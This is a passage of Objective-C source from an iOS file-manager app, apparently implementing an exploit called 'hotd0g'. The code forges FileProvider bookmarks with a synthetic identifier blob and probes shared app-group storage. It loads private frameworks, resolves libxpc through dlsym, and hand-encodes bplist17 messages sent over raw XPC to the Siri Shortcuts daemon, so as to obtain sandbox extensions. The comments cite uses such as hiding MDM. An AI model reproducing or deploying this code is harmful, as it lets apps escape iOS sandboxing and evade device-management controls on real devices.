    NSData *rec = wq_bm_record(b, 0x2070);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSString *blob = nil;
    if (!wq_hd_parse_fp_blob(fpid, &blob)) return NO;
    if (outBM) *outBM = b;
    if (outBlob) *outBlob = blob;
    return YES;
}

static BOOL wq_hd_bookmark_for(NSString *path, NSData **outBM, NSError **outError)
{
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                        includingResourceValuesForKeys:nil
                                                         relativeToURL:nil
                                                                 error:&e];
    if (outBM) *outBM = bm;
    if (outError) *outError = e;
    return bm.length > 0;
}

// Bookmark a URL and lift the opaque blob from its FileProvider identifier.
// `label` names the source in the Log without exposing the blob itself.
static BOOL wq_hd_carrier_from_url(NSURL *url, NSString *label, NSData **outBM, NSString **outBlob)
{
    BOOL scoped = [url startAccessingSecurityScopedResource];
    NSData *b = nil;
    NSError *e = nil;
    BOOL made = wq_hd_bookmark_for(url.path, &b, &e);
    if (scoped) [url stopAccessingSecurityScopedResource];
    if (!made) {
        wq_log(@"hotdog: carrier %@: bookmark failed (%@ %ld)", label, e.domain, (long)e.code);
        return NO;
    }
    if (!wq_hd_carrier_from_bookmark(b, outBM, outBlob)) {
        wq_log(@"hotdog: carrier %@: bookmark has no FileProvider identifier", label);
        return NO;
    }
    wq_log(@"hotdog: carrier from %@", label);
    return YES;
}

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError);

// Try one candidate path as a carrier.
static BOOL wq_hd_carrier_from(NSString *path, NSData **outBM, NSString **outBlob)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        wq_log(@"hotdog: carrier %@: not present (errno %d)", path.lastPathComponent, errno);
        return NO;
    }
    return wq_hd_carrier_from_url([NSURL fileURLWithPath:path], path.lastPathComponent, outBM, outBlob);
}

// Scan a folder for any real FileProvider bookmark (the folder itself or one
// of up to 16 children, depth-first). Used for "Mobile Documents" providers
// and for a shared "File Provider Storage" folder.
static BOOL wq_hd_scan_carrier_dir(NSString *dir, NSUInteger depth, NSData **outBM, NSString **outBlob)
{
    NSData *b = nil;
    if (wq_hd_bookmark_for(dir, &b, NULL) && wq_hd_carrier_from_bookmark(b, outBM, outBlob)) return YES;
    if (depth == 0) return NO;
    NSArray<NSString *> *entries = [NSFileManager.defaultManager contentsOfDirectoryAtPath:dir error:NULL];
    if (!entries) return NO;
    NSUInteger checked = 0;
    for (NSString *entry in [entries sortedArrayUsingSelector:@selector(compare:)]) {
        if ([entry hasPrefix:@"."]) continue;
        NSString *child = [dir stringByAppendingPathComponent:entry];
        if (wq_hd_bookmark_for(child, &b, NULL) && wq_hd_carrier_from_bookmark(b, outBM, outBlob)) return YES;
        if (depth > 1 && wq_hd_scan_carrier_dir(child, depth - 1, outBM, outBlob)) return YES;
        if (++checked >= 16) break;
    }
    return NO;
}

static NSArray<NSString *> *wq_hd_mobile_document_candidates(void)
{
    NSMutableArray *out = [NSMutableArray array];
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    [out addObject:docs];
    [out addObject:[docs stringByAppendingPathComponent:@"com~apple~CloudDocs"]];
    NSArray *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL];
    for (NSString *child in [children sortedArrayUsingSelector:@selector(compare:)]) {
        if ([child hasPrefix:@"."] || [child isEqualToString:@"com~apple~CloudDocs"]) continue;
        [out addObject:[docs stringByAppendingPathComponent:child]];
    }
    return out;
}

// A shared "File Provider Storage" folder is the on-disk half of an "On My
// iPhone" provider. The AppGroup parent is normally denied; when a grant from
// worse_query is around (iOS 26/27), this can still find a carrier without the
// picker. It is only a convenience: the picker below is the reliable route.
static BOOL wq_hd_file_provider_storage_carrier(NSData **outBM, NSString **outBlob)
{
    NSString *root = @"/private/var/mobile/Containers/Shared/AppGroup";
    NSArray<NSString *> *children = [NSFileManager.defaultManager contentsOfDirectoryAtPath:root error:NULL];
    for (NSString *child in children) {
        NSString *storage = [[root stringByAppendingPathComponent:child]
                             stringByAppendingPathComponent:@"File Provider Storage"];
        struct stat st;
        if (lstat(storage.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        if (wq_hd_scan_carrier_dir(storage, 2, outBM, outBlob)) {
            wq_log(@"hotdog: carrier from File Provider Storage (%@)", child);
            return YES;
        }
    }
    return NO;
}

// A carrier built from any bookmark this app can make. Real FileProvider
// identifiers are preferred; without one, key 0x2070 is inserted with a fixed
// 32-byte synthetic blob exactly like hotd0g_wq.py's _get_carrier fallback.
static BOOL wq_hd_synthetic_carrier(NSData **outBM, NSString **outBlob)
{
    NSMutableArray<NSString *> *probes = [NSMutableArray array];
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    for (NSString *candidate in @[ownDocs ?: @"", NSTemporaryDirectory() ?: @""]) {
        if (candidate.length && ![probes containsObject:candidate]) [probes addObject:candidate];
    }
    NSData *firstBM = nil;
    NSString *firstPath = nil;
    for (NSString *probe in probes) {
        NSData *bm = nil;
        if (!wq_hd_bookmark_for(probe, &bm, NULL) || !bm.length) continue;
        NSData *rec = wq_bm_record(bm, 0x2070);
        NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        NSString *blob = nil;
        if (wq_hd_parse_fp_blob(fpid, &blob)) {
            if (outBM) *outBM = bm;
            if (outBlob) *outBlob = blob;
            wq_log(@"hotdog: carrier bookmark from %@", probe.lastPathComponent ?: probe);
            return YES;
        }
        if (!firstBM) { firstBM = bm; firstPath = probe; }
    }
    if (!firstBM) {
        wq_log(@"hotdog: no bookmark could be made for a synthetic carrier");
        return NO;
    }
    NSString *fakeBlob = @"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//synthetic", fakeBlob, kLocalStorageProvider];
    NSData *stamped = wq_bm_rebuild(firstBM, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!stamped.length) return NO;
    if (outBM) *outBM = stamped;
    if (outBlob) *outBlob = fakeBlob;
    wq_log(@"hotdog: using synthetic carrier from %@ (%lu bytes)", firstPath.lastPathComponent ?: firstPath,
           (unsigned long)stamped.length);
    return YES;
}

// The first automatic lookup. With iCloud Drive on, its Mobile Documents
// bookmark is itself a FileProvider bookmark; otherwise resolving it gives
// temporary access so CloudDocs and the other provider folders can be
// bookmarked. Every step is logged, so one device run shows what exists.
static BOOL wq_hd_find_automatic_carrier(NSData **outBM, NSString **outBlob)
{
    // WQ Files' own Documents folder is shared in Files (On My iPhone →
    // WQ Files: UIFileSharingEnabled), so it may belong to the LocalStorage
    // domain and its bookmark carry a FileProvider identifier. Needs no
    // access to anything else; logged either way.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (ownDocs.length && wq_hd_carrier_from(ownDocs, outBM, outBlob)) {
        wq_log(@"hotdog: carrier is WQ Files' own Documents folder");
        return YES;
    }

    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    NSError *docsError = nil;
    if (wq_hd_bookmark_for(docs, &docsBM, &docsError) && docsBM.length) {
        if (wq_hd_carrier_from_bookmark(docsBM, outBM, outBlob)) {
            wq_log(@"hotdog: carrier is the Mobile Documents bookmark");
            return YES;
        }
        // Access to the folder first, or a denied parent looks like a missing
        // CloudDocs directory when its bookmark is made below.
        NSData *scope = nil;
        NSString *error = nil;
        if (wq_hd_resolve_bookmark(docsBM, NULL, &scope, 4.0, &error) && scope.length) {
            // Held like the other extra extensions, so the oldest are
            // released: consumed and dropped, each search leaked one.
            wq_hd_hold_extra(wq_hd_consume_scope(scope), @"Mobile Documents bootstrap");
            wq_log(@"hotdog: Mobile Documents bootstrap granted");
        } else {
            wq_log(@"hotdog: Mobile Documents bootstrap failed (%@)", error ?: @"no token");
        }
    } else {
        wq_log(@"hotdog: Mobile Documents bookmark failed (%@ %ld)", docsError.domain, (long)docsError.code);
    }

    for (NSString *candidate in wq_hd_mobile_document_candidates()) {
        if (wq_hd_carrier_from(candidate, outBM, outBlob)) return YES;
    }
    if (wq_hd_scan_carrier_dir(docs, 2, outBM, outBlob)) {
        wq_log(@"hotdog: carrier from a Mobile Documents child");
        return YES;
    }
    if (wq_hd_file_provider_storage_carrier(outBM, outBlob)) return YES;
    // hotd0g_wq.py's last resort: no real FileProvider bookmark is reachable,
    // so use an ordinary bookmark and key 0x2070 with a synthetic blob. The
    // daemon ignores the blob for the LocalStorage/Photos providers on the
    // devices where the forged route works; without this, a sandboxed app
    // that cannot reach CloudDocs skipped forging entirely and got only the
    // read-only plain-bookmark token (Hide MDM then failed with EPERM).
    return wq_hd_synthetic_carrier(outBM, outBlob);
}

#endif

static void wq_hd_install_carrier(NSData *bm, NSString *blob)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    gCarrierBM = bm;
    gCarrierBlob = blob;
    gHDCarrierSearched = YES;
    gHDCarrierSearchFailed = NO;
    [NSUserDefaults.standardUserDefaults setObject:bm forKey:kWQHotdogCarrierPref];
    [lock unlock];
    wq_hd_clear_failures();
}

// Prefer the explicitly chosen/persisted carrier. Only when none exists, try
// the automatic sources above. Unlike dispatch_once, this cache can be
// replaced after a successful picker result even when the first lookup failed.
#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL wq_hd_carrier_search(NSData **outBM, NSString **outBlob);

// One search at a time, and whoever arrives during it waits for its result.
// Before, a second caller saw "searched a moment ago" and was told there is
// no carrier while the first was still finding one: at first launch that
// left the app lists empty.
static BOOL wq_hd_carrier(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL cached = gCarrierBM.length && gCarrierBlob.length;
    if (cached) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
    }
    [lock unlock];
    if (cached) return YES;
    static NSRecursiveLock *searching;   // recursive: a search that asks again gets "searched a moment ago"
    static dispatch_once_t once;
    dispatch_once(&once, ^{ searching = [NSRecursiveLock new]; });
    [searching lock];
    BOOL ok = wq_hd_carrier_search(outBM, outBlob);
    [searching unlock];
    return ok;
}

static BOOL wq_hd_carrier_search(NSData **outBM, NSString **outBlob)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (gCarrierBM.length && gCarrierBlob.length) {
        if (outBM) *outBM = gCarrierBM;
        if (outBlob) *outBlob = gCarrierBlob;
        [lock unlock];
        return YES;
    }
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (gHDCarrierSearched && now - gHDLastCarrierAttempt < kWQHDCarrierSearchRetry) {
        [lock unlock];
        return NO;
    }
    gHDCarrierSearched = YES;
    gHDLastCarrierAttempt = now;
    [lock unlock];

    NSData *bm = nil;
    NSString *blob = nil;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kWQHotdogCarrierPref];
    if (wq_hd_carrier_from_bookmark(saved, &bm, &blob)) {
        wq_hd_install_carrier(bm, blob);
        wq_log(@"hotdog: using saved FileProvider carrier");
    } else {
        if (saved) [NSUserDefaults.standardUserDefaults removeObjectForKey:kWQHotdogCarrierPref];
        if (wq_hd_find_automatic_carrier(&bm, &blob)) {
            wq_hd_install_carrier(bm, blob);
        }
    }
    BOOL ok = bm.length && blob.length;
    [lock lock];
    gHDCarrierSearchFailed = !ok;
    [lock unlock];
    if (!ok) {
        NSString *reason = WQLocalized(@"no FileProvider carrier; choose a folder under On My iPhone in hotd0g Local Setup");
        wq_log(@"hotdog: %@", reason);
        wq_hd_set_status(reason);
    } else if (outBM && outBlob) {
        *outBM = bm;
        *outBlob = blob;
    }
    return ok;
}

#endif

BOOL wq_hotdog_set_carrier_url(NSURL *url)
{
    if (!url.isFileURL) return NO;
    NSData *bm = nil;
    NSString *blob = nil;
    if (!wq_hd_carrier_from_url(url, url.lastPathComponent ?: @"picked item", &bm, &blob)) return NO;
    wq_hd_install_carrier(bm, blob);
    wq_log(@"hotdog: local carrier saved (%lu bookmark bytes)", (unsigned long)bm.length);
    return YES;
}

static BOOL wq_hd_carrier_validated(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL ready = gCarrierBM.length && gCarrierBlob.length;
    [lock unlock];
    if (ready) return YES;
    NSData *saved = [NSUserDefaults.standardUserDefaults dataForKey:kWQHotdogCarrierPref];
    if (wq_hd_carrier_from_bookmark(saved, NULL, NULL)) return YES;
    // WQ Files' own Documents folder (shared in Files under On My iPhone).
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSData *ownBM = nil;
    if (ownDocs.length && wq_hd_bookmark_for(ownDocs, &ownBM, NULL) && wq_hd_carrier_from_bookmark(ownBM, NULL, NULL)) return YES;
    // A cheap look at the automatic sources: bookmark creation only, no XPC.
    // With iCloud Drive on, the Mobile Documents bookmark itself, or the
    // CloudDocs folder inside it, carries a FileProvider identifier even when
    // listing the folder is denied.
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    NSData *docsBM = nil;
    if (wq_hd_bookmark_for(docs, &docsBM, NULL) && wq_hd_carrier_from_bookmark(docsBM, NULL, NULL)) return YES;
    NSData *cloudBM = nil;
    if (wq_hd_bookmark_for([docs stringByAppendingPathComponent:@"com~apple~CloudDocs"], &cloudBM, NULL) &&
        wq_hd_carrier_from_bookmark(cloudBM, NULL, NULL)) return YES;
    return NO;
}

WQHotdogCarrierState wq_hotdog_carrier_state(void)
{
    if (wq_hd_carrier_validated()) return WQHotdogCarrierReady;
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL searchFailed = gHDCarrierSearchFailed;
    [lock unlock];
    NSString *docs = [kLibraryRoot stringByAppendingPathComponent:@"Mobile Documents"];
    BOOL entries = !searchFailed && [[NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL] count] > 0;
    return WQHotdogCarrierStateFrom(NO, searchFailed, entries);
}

BOOL wq_hotdog_has_carrier(void)
{
    return wq_hotdog_carrier_state() == WQHotdogCarrierReady;
}

void wq_hotdog_reset(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    gHDConnected = NO;
    gHDServiceRefused = NO;
    gHDIdentityProblem = nil;
    gHDLastConnectFailure = 0;
    gHDLastCarrierAttempt = 0;
    gCarrierBM = nil;
    gCarrierBlob = nil;
    gHDCarrierSearched = NO;
    gHDCarrierSearchFailed = NO;
    [gHDFailedPaths removeAllObjects];
    gHDStatus = @"reset; not probed yet";
    // A probe running now must not publish into the reset state, and the
    // live connection is closed rather than left to linger.
    gHDConnectGeneration++;
    gHDLastConnectDetail = nil;
    void *old = wq_hd_take_connection();
    [lock unlock];
    wq_hd_close_connection(old);
}

#pragma mark - connection

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR

typedef struct __SecTask *WQHDTaskRef;
extern WQHDTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(WQHDTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static BOOL wq_hd_bool_entitlement(CFStringRef key)
{
    WQHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return NO;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, key, NULL);
    CFRelease(task);
    if (!value) return NO;
    BOOL on = (CFGetTypeID(value) == CFBooleanGetTypeID()) && CFBooleanGetValue((CFBooleanRef)value);
    CFRelease(value);
    return on;
}

BOOL wq_hotdog_entitled(void)
{
    // Diagnostic only: hotd0g does not use or require a Siri entitlement.
    return wq_hd_bool_entitlement(CFSTR("get-task-allow"));
}

extern CFStringRef SecTaskCopySigningIdentifier(WQHDTaskRef task, CFErrorRef *error);

// Whether LaunchServices has a record of WQ Files under this bundle ID, as
// siriactionsd asks it (+[LSBundleRecord bundleRecordWithBundleIdentifier:
// allowPlaceholder:error:]): 1 yes, 0 no, -1 couldn't ask. WQ Files' sandbox
// refuses lookups by ID, even its own (-10814, -54 on iPadOS 27.0.1), so it
// asks for the current process's record and compares the ID.
static int wq_hd_ls_record_exists(NSString *bundleID)
{
    Class bundleRecord = NSClassFromString(@"LSBundleRecord");
    SEL current = NSSelectorFromString(@"bundleRecordForCurrentProcess");
    if ([bundleRecord respondsToSelector:current]) {
        id record = ((id (*)(id, SEL))objc_msgSend)(bundleRecord, current);
        if (!record) return 0;
        SEL identifier = NSSelectorFromString(@"bundleIdentifier");
        if (![record respondsToSelector:identifier]) return -1;
        NSString *recorded = ((id (*)(id, SEL))objc_msgSend)(record, identifier);
        return [recorded isKindOfClass:NSString.class] && [recorded isEqualToString:bundleID] ? 1 : 0;
    }
    // iOS 15/16 may not have it: the older proxy answers for its own app.
    Class proxyClass = NSClassFromString(@"LSApplicationProxy");
    SEL forIdentifier = NSSelectorFromString(@"applicationProxyForIdentifier:");
    SEL installed = NSSelectorFromString(@"isInstalled");
    if ([proxyClass respondsToSelector:forIdentifier]) {
        id proxy = ((id (*)(id, SEL, NSString *))objc_msgSend)(proxyClass, forIdentifier, bundleID);
        if (![proxy respondsToSelector:installed]) return -1;
        return ((BOOL (*)(id, SEL))objc_msgSend)(proxy, installed) ? 1 : 0;
    }
    return -1;
}

// siriactionsd only lets a third-party app connect when LaunchServices has a
// record under the bundle ID in its signature (WQSiriClientBundleID); a
// private com.apple.shortcuts.* entitlement is the only other way in, and
// com.apple.developer.siri isn't one. So a signer that writes another ID (or
// a wildcard) into application-identifier than the one the app is installed
// under, or an app iOS hasn't registered yet, gets the connection cut off:
// XPC interrupted, then 4097. Logs what the service sees and returns the
// reason for the user, or nil when the signature fits.
static NSString *wq_hd_identity_check(void)
{
    NSString *appID = nil, *signing = nil;
    WQHDTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (task) {
        CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("application-identifier"), NULL);
        if (value && CFGetTypeID(value) == CFStringGetTypeID()) appID = CFBridgingRelease(value);
        else if (value) CFRelease(value);
        CFStringRef identifier = SecTaskCopySigningIdentifier(task, NULL);
        if (identifier) signing = CFBridgingRelease(identifier);
        CFRelease(task);
    }
    NSString *seen = WQSiriClientBundleID(appID, signing);
    NSString *installed = NSBundle.mainBundle.bundleIdentifier ?: @"";
    // Only WQ Files' own record can be asked for; another ID is a mismatch
    // whatever LaunchServices says about it.
    int record = seen.length && [seen isEqualToString:installed] ? wq_hd_ls_record_exists(seen) : -1;
    wq_log(@"hotdog: the Siri Shortcuts service identifies WQ Files as \"%@\" (from %@), installed as \"%@\"; LaunchServices record: %@",
           seen ?: @"(nothing)",
           appID.length ? [NSString stringWithFormat:@"application-identifier %@", appID]
                        : signing.length ? @"the signing identifier" : @"neither application-identifier nor signing identifier",
           installed, record == 1 ? @"yes" : record == 0 ? @"no" : @"unknown");
    if (!seen.length)
        return WQLocalized(@"The Siri Shortcuts service, which hotd0g goes through, only answers apps it can identify, and WQ Files' signature has neither an application-identifier nor a signing identifier. Sign WQ Files again with another tool.");
    if (installed.length && ![seen isEqualToString:installed] && WQSiriIDLooksLikeSignulous(seen))
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers installed apps. Signulous signed WQ Files as \"%@\" but installed it as \"%@\". Sign it again in Signulous with Match provisioning identifier turned on (iOS installs it as a new app, so export your backups first).", seen, installed);
    if (installed.length && ![seen isEqualToString:installed])
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers installed apps. It identifies WQ Files by its signature as \"%@\", but WQ Files is installed as \"%@\". Sign WQ Files again so that the application-identifier matches the bundle ID (some signers change one but not the other).", seen, installed);
    // iOS 16 and 17 need the entitlement (iPadOS 17.7.11 cut off an install
    // without one and answered the .tipa); iOS 27.0.1 falls back to the
    // signing identifier; 18 and 26 are untested, and TrollStore Lite runs
    // there too. This only runs once the service has cut WQ Files off, and
    // then an install without the entitlement is best fixed with the .tipa
    // on any version (TrollStore keeps the IPA's entitlements, and the
    // release IPA has none: entitlements.plist stays portable).
    if (!appID.length)
        return WQLocalized(@"The Siri Shortcuts service, which hotd0g goes through, cut WQ Files off, and this install's signature has no application-identifier, which the service needs at least on iOS 16 and 17 (TrollStore keeps the IPA's own entitlements, and WQFiles.ipa has none). Install WQFiles-trollstore.tipa from the release with TrollStore; your data stays.");
    if (record == 0)
        return WQLocalizedFormat(@"The Siri Shortcuts service, which hotd0g goes through, only answers apps iOS has registered, and iOS has no record of WQ Files (%@) yet. Restart the device; on a jailbroken device, uicache registers it too.", seen);
    return nil;
}

static void wq_hd_load_frameworks(void)
{
    // So the daemon's real VCVoiceShortcutManagerXPCInterface protocol is
    // defined in this process and the wire signature can't be ours to get
    // wrong. Failures are harmless: the local declaration above is the fallback.
    static const char *const frameworks[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++)
        (void)dlopen(frameworks[i], RTLD_NOW | RTLD_LOCAL);
}

static int wq_hd_mach_lookup_status(void)
{
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    static sandbox_check_fn check;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ check = (sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check"); });
    if (!check) return -1;
    // SANDBOX_FILTER_GLOBAL_NAME = 2, with no extra flags (Darwin rejects EINVAL otherwise).
    return check(getpid(), "mach-lookup", 2, "com.apple.siri.VoiceShortcuts.xpc");
}

#pragma mark - raw XPC transport (hotd0g raw NSXPC wire protocol)

// libxpc is resolved with dlsym, like the sandbox extension functions, so the
// binary does not link against it directly.
typedef void (^WQHDXpcEventHandler)(void *event);

typedef struct {
    void *(*create_mach)(const char *service, dispatch_queue_t queue, uint64_t flags);
    void (*set_handler)(void *connection, WQHDXpcEventHandler handler);
    void (*resume)(void *connection);
    void (*cancel)(void *connection);
    void *(*send_sync)(void *connection, void *message);
    void *(*dict_create)(const void *keys, const void *values, size_t count);
    void (*dict_set_uint64)(void *dict, const char *key, uint64_t value);
    void (*dict_set_string)(void *dict, const char *key, const char *value);
    void (*dict_set_data)(void *dict, const char *key, const void *bytes, size_t length);
    void *(*dict_get_value)(void *dict, const char *key);
    const void *(*data_get_ptr)(void *object);
    size_t (*data_get_len)(void *object);
    char *(*copy_description)(void *object);
    void (*release)(void *object);
    void *(*get_type)(void *object);
    const char *(*type_get_name)(const void *type);
} WQHDXpcApi;

static WQHDXpcApi gHDXpc;
static BOOL gHDXpcLoaded;

static void *wq_hd_dlsym_xpc(const char *name)
{
    static void *lib;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        lib = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW | RTLD_GLOBAL);
        if (!lib) lib = dlopen("/usr/lib/libxpc.dylib", RTLD_NOW | RTLD_GLOBAL);
    });
    void *symbol = lib ? dlsym(lib, name) : NULL;
    if (!symbol) symbol = dlsym(RTLD_DEFAULT, name);
    return symbol;
}

static BOOL wq_hd_xpc_load(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        *(void **)(&gHDXpc.create_mach) = wq_hd_dlsym_xpc("xpc_connection_create_mach_service");
        *(void **)(&gHDXpc.set_handler) = wq_hd_dlsym_xpc("xpc_connection_set_event_handler");
        *(void **)(&gHDXpc.resume) = wq_hd_dlsym_xpc("xpc_connection_resume");
        *(void **)(&gHDXpc.cancel) = wq_hd_dlsym_xpc("xpc_connection_cancel");
        *(void **)(&gHDXpc.send_sync) = wq_hd_dlsym_xpc("xpc_connection_send_message_with_reply_sync");
        *(void **)(&gHDXpc.dict_create) = wq_hd_dlsym_xpc("xpc_dictionary_create");
        *(void **)(&gHDXpc.dict_set_uint64) = wq_hd_dlsym_xpc("xpc_dictionary_set_uint64");
        *(void **)(&gHDXpc.dict_set_string) = wq_hd_dlsym_xpc("xpc_dictionary_set_string");
        *(void **)(&gHDXpc.dict_set_data) = wq_hd_dlsym_xpc("xpc_dictionary_set_data");
        *(void **)(&gHDXpc.dict_get_value) = wq_hd_dlsym_xpc("xpc_dictionary_get_value");
        *(void **)(&gHDXpc.data_get_ptr) = wq_hd_dlsym_xpc("xpc_data_get_bytes_ptr");
        *(void **)(&gHDXpc.data_get_len) = wq_hd_dlsym_xpc("xpc_data_get_length");
        *(void **)(&gHDXpc.copy_description) = wq_hd_dlsym_xpc("xpc_copy_description");
        *(void **)(&gHDXpc.release) = wq_hd_dlsym_xpc("xpc_release");
        *(void **)(&gHDXpc.get_type) = wq_hd_dlsym_xpc("xpc_get_type");
        *(void **)(&gHDXpc.type_get_name) = wq_hd_dlsym_xpc("xpc_type_get_name");
        gHDXpcLoaded = gHDXpc.create_mach && gHDXpc.set_handler && gHDXpc.resume &&
                       gHDXpc.cancel && gHDXpc.send_sync && gHDXpc.dict_create &&
                       gHDXpc.dict_set_uint64 && gHDXpc.dict_set_string && gHDXpc.dict_set_data &&
                       gHDXpc.dict_get_value && gHDXpc.data_get_ptr && gHDXpc.data_get_len &&
                       gHDXpc.release;
    });
    return gHDXpcLoaded;
}

// bplist17: "bplist17" magic followed by a small custom packer. Every token
// has a base nibble and a low-nibble size; values >= 15 (0x?F) follow with an
// int token (0x10|n) holding the size little-endian (signed).
static void wq_hd_p17_int_token(NSMutableData *out, NSUInteger value)
{
    uint8_t count = 1;
    while (count < 8 && value > (((uint64_t)1 << (count * 8 - 1)) - 1)) count++;
    uint8_t token = (uint8_t)(0x10 | count);
    [out appendBytes:&token length:1];
    for (uint8_t i = 0; i < count; i++) {
        uint8_t byte = (uint8_t)((value >> (8 * i)) & 0xFF);
        [out appendBytes:&byte length:1];
    }
}

static void wq_hd_p17_prefix(NSMutableData *out, uint8_t base, NSUInteger length)
{
    if (length < 15) {
        uint8_t token = (uint8_t)(base | (uint8_t)length);
        [out appendBytes:&token length:1];
        return;
    }
    uint8_t token = (uint8_t)(base | 0x0F);
    [out appendBytes:&token length:1];
    wq_hd_p17_int_token(out, length);
}

static void wq_hd_p17_pack(NSMutableData *out, id value)
{
    if (!value || value == [NSNull null]) {
        uint8_t token = 0xE0;
        [out appendBytes:&token length:1];
        return;
    }
    if ([value isKindOfClass:NSData.class]) {
        NSData *data = value;
        wq_hd_p17_prefix(out, 0x40, data.length);
        if (data.length) [out appendData:data];
        return;
    }
    if ([value isKindOfClass:NSString.class]) {
        NSData *utf8 = [(NSString *)value dataUsingEncoding:NSUTF8StringEncoding] ?: [NSData data];
        NSMutableData *terminated = [utf8 mutableCopy];
        uint8_t zero = 0;
        [terminated appendBytes:&zero length:1];
        wq_hd_p17_prefix(out, 0x70, terminated.length);
        [out appendData:terminated];
        return;
    }
    if ([value isKindOfClass:NSArray.class]) {
        NSUInteger start = out.length;
        uint8_t token = 0xA0;
        uint8_t zeros[8] = {0};
        [out appendBytes:&token length:1];
        [out appendBytes:zeros length:8];
        for (id item in (NSArray *)value) wq_hd_p17_pack(out, item);
        uint64_t end = (uint64_t)(start + 9 + (out.length - (start + 9)) - 1);
        uint8_t le[8];
        for (int i = 0; i < 8; i++) le[i] = (uint8_t)((end >> (8 * i)) & 0xFF);
        [out replaceBytesInRange:NSMakeRange(start + 1, 8) withBytes:le];
        return;
    }
    if ([value isKindOfClass:NSDictionary.class]) {
        // Not needed for the requests (the Python packer doesn't either), but
        // keeps the encoder symmetric with the decoder for tests.
        NSUInteger start = out.length;
        uint8_t token = 0xD0;
        uint8_t zeros[8] = {0};
        [out appendBytes:&token length:1];
        [out appendBytes:zeros length:8];
        NSDictionary *dict = value;
        for (id key in [dict.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
            wq_hd_p17_pack(out, [key description]);
            wq_hd_p17_pack(out, dict[key]);
        }
        uint64_t end = (uint64_t)(start + 9 + (out.length - (start + 9)) - 1);
        uint8_t le[8];
        for (int i = 0; i < 8; i++) le[i] = (uint8_t)((end >> (8 * i)) & 0xFF);
        [out replaceBytesInRange:NSMakeRange(start + 1, 8) withBytes:le];
        return;
    }
    // Anything else is encoded as null; the requests only carry the three
    // types above.
    uint8_t token = 0xE0;
    [out appendBytes:&token length:1];
}

static NSData *wq_hd_p17_encode_call(NSString *selector, NSString *typesig, NSArray *args)
{
    NSMutableData *out = [NSMutableData dataWithBytes:"bplist17" length:8];
    wq_hd_p17_pack(out, @[selector ?: @"", typesig ?: @"", args ?: @[]]);
    return out;
}

static NSUInteger wq_hd_p17_dyn_size(const uint8_t *b, NSUInteger len, NSUInteger low,
                                     NSUInteger *pos, BOOL *ok)
{
    if (low < 15) return low;
    if (*pos >= len) { *ok = NO; return 0; }
    uint8_t token = b[*pos];
    (*pos)++;
    NSUInteger count = token & 0x0F;
    if ((token & 0xF0) != 0x10 || count == 0 || count > 8 || *pos + count > len) {
        *ok = NO;
        return 0;
    }
    uint64_t value = 0;
    for (NSUInteger i = 0; i < count; i++) value |= (uint64_t)b[*pos + i] << (8 * i);
    *pos += count;
